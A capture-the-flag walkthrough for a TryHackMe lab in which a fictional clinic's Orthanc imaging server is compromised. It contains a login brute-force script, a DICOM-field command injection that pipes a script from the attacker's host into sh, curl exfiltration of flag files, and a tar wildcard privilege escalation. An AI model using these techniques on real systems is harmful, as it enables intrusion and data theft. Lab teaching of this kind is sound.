# Side Quest 3 - Doctor's Orders

Created By: Shankar Adhikary (hacker_anna)

This guide accompanies the room [SQ3: Doctor's Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp), from Advent of Cyber 2026. The path goes through clues on a fictional social network, a DICOM console, a command injection in Orthanc, and a backup task that runs as `root`. The room asks for three answers: the PACS AE Title, the user flag, and the administrator flag.

Use a Linux machine connected to the TryHackMe VPN, or the AttackBox. Your own machine helps keep the scripts, files, and history between sessions. Replace the example addresses with those of your instance. The commands below are intended for this room's Lab Machine.

## 1. Identify the services

Start the Lab Machine and copy the IP shown by the room. On your attack machine:

```bash
export TARGET='IP_DA_LAB_MACHINE'
nmap -Pn -p- -oN portas.txt "$TARGET"
nmap -Pn -sV -p 22,8080,11112 "$TARGET"
```

The web portal responds at `http://<TARGET>:8080/`; port `11112` accepts DICOM associations. SSH requires a public key and is not needed for the path described here. On the portal, look for the **Town Cryer**, **Handle Hunter**, **Trekkie**, and **PeakBook** pages.

The Python examples use `requests`, `pydicom`, and `pynetdicom`. If needed, set up a virtual environment in your working directory:

```bash
python3 -m venv .venv
. .venv/bin/activate
python -m pip install requests pydicom pynetdicom
```

## 2. Follow the clues to the AE Title

Search for `clinic` in Town Cryer. The post that mentions the clinic leads to the profile `RidgeRunner_84`. The profile mentions `cherry pie` and the reuse of the same username. Another Town Cryer discussion, at `/towncryer/thread/7`, explains the password pattern: a word from the posts followed by a year. Handle Hunter confirms the same identifier is present in more than one service.

Build a small list of variations of the word, without spaces, with plausible years. The PeakBook form uses `login` and `password`; a valid login redirects the request. This example indicates which combination worked without printing the password:

```python
import os
import requests

base = f"http://{os.environ['TARGET']}:8080"
session = requests.Session()
for year in range(1970, 2027):
    for stem in ("cherrypie", "Cherrypie", "CherryPie"):
        response = session.post(
            base + "/peakbook/",
            data={"login": "RidgeRunner_84", "password": stem + str(year)},
            allow_redirects=False,
            timeout=5,
        )
        if response.status_code in (301, 302, 303):
            print("Variante e ano aceitos:", stem, year)
            raise SystemExit
```

You can save the block as `testar_peakbook.py` and run it with `python3 testar_peakbook.py`. Log in to PeakBook with the identified combination. In the conversation with **Dr Will**, at `/peakbook/messages/11`, open the attached image. If needed, use the link `/peakbook/attachment/13` while authenticated. The photo of the DICOM console contains two distinct values: the PACS **Called AE Title** and the imaging device's **Calling AE Title**. Note both. The first is the answer to the task; the second will be used when sending the DICOM image.

If `echoscu` is available, verify the PACS value before answering:

```bash
export CALLED_AE='VALOR_DO_CALLED_AE_TITLE_DA_FOTO'
export CALLING_AE='VALOR_DO_CALLING_AE_TITLE_DA_FOTO'
echoscu -v -aec "$CALLED_AE" "$TARGET" 11112
```

An accepted association and a successful C-ECHO confirm that the title matches the service. The photo also shows a configuration address, but use the IP of the Lab Machine and the DICOM port discovered on the current instance. Enter the **Called AE Title** for the first question.

Answer: `[REDACTED]`

## 3. Send a DICOM image and get the user flag

The service accepts images via C-STORE. The [DICOM send script](scripts/sq3_dicom_store.py), adapted from the test used in this room, creates a one-pixel *Secondary Capture* image and lets you set `InstitutionName`. Clone this repository and enter this guide's directory, or download the script and adjust the path used in the commands.

On the target's Orthanc, the Lua callback archives the received image and reads the `InstitutionName` field:

```lua
local site = tags["InstitutionName"] or "UNKNOWN"
os.execute(NOTIFY .. " " .. site .. " " .. instanceId)
```

The value of `site` goes into a shell command without sanitization. Therefore, a command substitution in this field is executed by the `orthanc` process. To observe the execution and receive the flags, choose an address on your attack machine that is reachable from the target:

```bash
export CALLBACK_IP='IP_DA_SUA_MAQUINA_ALCANCAVEL_PELO_ALVO'
```

Keep the terminal that holds the variables `TARGET`, `CALLED_AE`, `CALLING_AE`, and `CALLBACK_IP` to create the file `s` and send images. Open two other terminals only for the servers. In the first of them, go to the same working directory and start the file server. It will serve the script named `s`:

```bash
python3 -m http.server 9998 --bind 0.0.0.0
```

In the second additional terminal, keep an HTTP receiver running for the results sent by the Lab Machine:

```bash
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer

class Receiver(BaseHTTPRequestHandler):
    def do_POST(self):
        size = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(size).decode(errors="replace")
        print(f"\n{self.path}\n{body}", flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK\n")

HTTPServer(("0.0.0.0", 9999), Receiver).serve_forever()
PY
```

Create `s` to send the process identity and the user flag to the receiver. Run this command in the same directory as the file server:

```bash
cat > s <<EOF
#!/bin/sh
{ id; cat /var/lib/orthanc/user.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/user
EOF
```

In the original terminal, inside this guide's directory, send the image. The `printf` builds the command substitution text without executing it on the local machine; `${IFS}` stands for the space inside the DICOM value. The field is limited to 64 bytes.

```bash
export INSTITUTION="$(printf '$(curl${IFS}http://%s:9998/s|sh)' "$CALLBACK_IP")"
python scripts/sq3_dicom_store.py \
  --target "$TARGET" \
  --called-ae "$CALLED_AE" \
  --calling-ae "$CALLING_AE" \
  --institution "$INSTITUTION"
```

C-STORE should return `0x0000`. The receiver shows `uid=... (orthanc)` and the contents of `user.txt`. Use the flag received for the second question. If C-STORE works but there is no callback, check whether the target can reach `CALLBACK_IP` on ports `9998` and `9999`, whether both servers are running, and whether the file `s` is in the served directory.

Answer: `[REDACTED]`

## 4. Explore the backup and get the administrator flag

Running as `orthanc`, check the task configuration and the permissions on the archive directory. Temporarily replace the contents of `s` with this enumeration script and send another image with the same DICOM command:

```bash
cat > s <<EOF
#!/bin/sh
{
  id
  cat /etc/cron.d/orthanc-backup
  cat /opt/cypher-imaging/bin/backup-archive.sh
  ls -ld /var/lib/orthanc/archive
} | curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/enum
EOF
```

The task runs `/opt/cypher-imaging/bin/backup-archive.sh` as `root` every five minutes. The script enters `/var/lib/orthanc/archive` and calls `tar czf /var/backups/orthanc-archive.tgz *`. The directory belongs to `orthanc` and can be changed by that user. Because the `*` is expanded by the shell, files whose names start with `--` are interpreted by GNU tar as options.

Prepare a script for the next cron run. It creates `payload.sh` and two files that become the tar options `--checkpoint=1` and `--checkpoint-action=exec=sh payload.sh`. The checkpoint action runs `payload.sh` with the privileges of the backup task:

```bash
cat > s <<EOF
#!/bin/sh
set -eu
cd /var/lib/orthanc/archive
cat > payload.sh <<'ROOT_PAYLOAD'
#!/bin/sh
{ id; cat /root/root.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/root
ROOT_PAYLOAD
chmod 0755 payload.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh'
EOF
```

Send another DICOM image with the command from section 3. Wait for the task's next run (up to five minutes). The receiver should show `uid=0(root)` along with the contents of `root.txt`. Enter this flag for the third question.

Answer: `[REDACTED]`

## 5. Remove the temporary files

After confirming the three answers, use the same C-STORE method to remove only the files created in the lab directory:

```bash
cat > s <<'EOF'
#!/bin/sh
cd /var/lib/orthanc/archive || exit 1
rm -f -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh' \
  payload.sh
EOF
```

Send one last image with the DICOM command from section 3. Shut down the local servers and the Lab Machine when you no longer need them.

## Helper files

- [sq3_dicom_store.py](scripts/sq3_dicom_store.py) - creates and sends a minimal DICOM image via C-STORE, with the `InstitutionName` field set for the test.

[Back to the 2026 Side Quests](README.md)
